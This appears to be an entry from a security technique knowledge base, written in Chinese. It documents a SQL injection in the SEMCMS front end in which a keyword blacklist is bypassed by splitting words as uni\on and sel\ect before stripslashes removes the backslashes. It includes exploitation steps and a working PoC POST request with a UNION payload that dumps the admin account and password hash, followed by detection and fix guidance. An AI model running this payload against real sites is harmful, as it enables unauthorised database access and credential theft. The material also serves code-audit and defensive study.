---
id: web-generic-sqli-keyword-blacklist-stripslashes-split-backslash-bypass
title: PHP 关键词黑名单先于 stripslashes：把 union/select 拆成 uni\on、sel\ect 的 UNION 注入
type: scenario
domain: web
path: web/generic/sqli
technique: keyword-blacklist-stripslashes-split-backslash
aliases:
- uni\on sel\ect
- 反斜杠拆关键词
- stripslashes 顺序绕过
- verify_str 绕过
- 黑名单在 stripslashes 之前
- SEMCMS 前台注入
tags:
- php
- sqli
- mysql
- blacklist
- stripslashes
- waf-bypass
- code-audit
- union
- credential-dump
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V827
  verified_at: '2026-11-15T19:10:31+08:00'
  notes: 已对照原文与29张截图核对：verify_str 的 inject_check_sql 黑名单正则（含 select/union/update/insert/\'/=/</%/between/\*/into/load_file/outfile）在 test_input 的 stripslashes 之前执行，uni\on/sel\ect 拆分绕过与还原过程（图6 se\lect→select）成立；languageID 数字型拼接 select * from sc_tagandseo where languageID=$Language，POST payload 列数14、concat(user_admin,0x2d,user_ps) 回显到 <title>（Admin-c4ca…，MD5）均与截图一致；mysqli::query 不支持堆叠的表述与原文一致。dedup 最高候选 login-quote-escape-tab 与 stripslashes-cancel-addslashes 均非同链（前者反斜杠吞引号+盲注、后者抵消 addslashes），理由成立。未验证点：未复现环境；CMS 名 SEMCMS，原文未给版本号故未设版本。
---

## 一句话结论

当应用先用黑名单正则检查关键词、再在后续清理函数里调用 `stripslashes` 时，把关键词拆成 `uni\on`、`sel\ect` 可以躲过正则，随后的 `stripslashes` 又去掉反斜杠还原出完整关键词，于是在无引号的数字型拼接点执行 UNION 查询；SEMCMS 前台 `languageID` 参数即为此类，可一次查询并回显管理员账号密码。

## 原理

- **过滤顺序错误**：入口 `contorl.php` 定义 `inject_check_sql()`，正则黑名单为 `/select|insert|=|%|<|between|update|\'|\*|union|into|load_file|outfile/i`；参数先经 `verify_str()` 做黑名单检查，检查通过后代码又调用 `test_input()`，其中依次执行 `str_replace("%","percent")`、`trim()`、**`stripslashes()`**、`htmlspecialchars(..., ENT_QUOTES)`。黑名单针对的是含反斜杠的原始输入，`stripslashes` 发生在检查之后，把攻击者插入的反斜杠全部删掉。
- **关键词拆分**：`uni\on` 不匹配正则中的 `union`，`sel\ect` 不匹配 `select`；`stripslashes` 去掉 `\` 后两者恢复为 `union`、`select`，成功进入 SQL。
- **无引号注入上下文**：目标语句是 `select * from sc_tagandseo where languageID=$Language`，`$Language` 未加引号，是数字型拼接点，不需要单引号闭合；黑名单里的 `'`、`=` 都不会被触发。取 `-` 用十六进制 `0x2d` 规避（避免 `=` 与引号）。
- **回显**：查询结果第一行被赋给 `$tag_indexmetatit`，非空时成为页面标题 `$indextitle` 并直接 `echo` 到 HTML `<title>`；因此 UNION 查询结果直接回显在响应中。
- **不能堆叠**：使用 `mysqli::query()` 而非 `multi_query()`，注入只支持 UNION/单语句，不能堆叠执行；但 UNION 已足够读取 `sc_user` 表的管理员账号与密码。
- **利用面**：`web_inc.php` 被所有前台文件包含，注入点可从前台任意入口触发，区别只是并非每个页面都有回显位置。

## 触发条件

- 应用采用「先黑名单检查、后 stripslashes」的参数清理顺序（本场景为 SEMCMS 的 `verify_str()` + `test_input()`）。
- 注入点位于数字型拼接上下文（无引号包裹），或攻击者能配合其它技巧处理引号。
- 数据库为 MySQL，且当前语句可用 UNION（列数匹配、可读目标表）。
- 页面会把查询结果回显（本场景为 SEO 标题写入 `<title>`）；无回显时需改用盲注。
- 注入参数未被其它 WAF/框架层再次过滤反斜杠。

## 利用步骤

1. 定位所有前台都会包含的公共文件（如 `Include/web_inc.php`），找其中直接拼接请求参数的 SQL 语句；本场景为 `languageID` 经 `test_input(verify_str($_POST["languageID"]))` 后拼入 `where languageID=$Language`。
2. 用 `order by`/列数探测确定目标表列数（本场景 `sc_tagandseo` 为 14 列）。
3. 构造不含引号与 `=` 的 UNION 语句，关键词内插入反斜杠：`-1 uni\on sel\ect 1,concat(user_admin,0x2d,user_ps),3,4,5,6,7,8,9,10,11,12,13,14 from sc_user`。
4. POST 到任意前台页面（如 `POST /semcms/index.php`，体为 `languageID=<payload>`）。
5. 检查响应 `<title>`：`stripslashes` 还原关键词后语句执行，标题中返回 `管理员账号-密码`。
6. 若目标改用了参数化查询或调换了清理顺序，该 payload 失效，需重新审计。

## PoC

```http
POST /semcms/index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

languageID=-1 uni\on sel\ect 1,concat(user_admin,0x2d,user_ps),3,4,5,6,7,8,9,10,11,12,13,14 from sc_user
```

响应中的页面标题形如：

```html
<title>Admin-c4ca4238a0b923820dcc509a6f75849b</title>
```

即 `sc_user` 表管理员的账号与密码（示例为 MD5 值）。上述 payload 中 `uni\on`、`sel\ect` 绕黑名单，`0x2d` 为 `-` 的十六进制，全程不含单引号与 `=`。

## 变体与关联

- 变体：任何「先关键字黑名单、后 stripslashes」的清理链都可用同一思路拆分被拦截的关键词（`inf\ormation_schema`、`lo\ad_file` 等）。
- 变体：同一 CMS 中其它直接拼接点也可用相同绕过；回显位置不同时改用时间/布尔盲注。
- 关联：[[web-generic-sqli-stripslashes-cancel-addslashes]]（同为 stripslashes 造成的转义失效，但那条链是抵消 addslashes 的引号转义，本条是绕过关键词黑名单）；[[web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii]]（大小写敏感黑名单 + 反斜杠吞引号，思路同属黑名单缺陷但利用点不同）；[[web-generic-sqli-blind-filter-bypass-functions]]（其它过滤绕过函数）。

## 检测与防御

- 修复：改用参数化查询/预处理语句，彻底消除拼接；数字型参数强制 `intval`/类型转换。
- 过滤顺序：任何解码、去反斜杠、去空白等规范化操作必须发生在黑名单/白名单校验之前，且校验后不得再修改字符串；不要依赖关键词黑名单。
- 检测特征：请求中出现被反斜杠拆开的关键词（`uni\on`、`sel\ect`、`inf\ormation_schema`）、数字型参数中的 `-1 union`、`0x2d`/`concat(` 等 UNION 特征；响应标题/页面中出现异常拼接的账号密码格式。
- WAF：对反斜杠穿插关键词、`union`/`select` 变形做归一化检测；关注同一参数短时间内的大量 UNION/order by 探测。
- 权限：数据库账号最小权限，禁止读业务无关库表；管理后台口令使用强哈希并定期轮换。
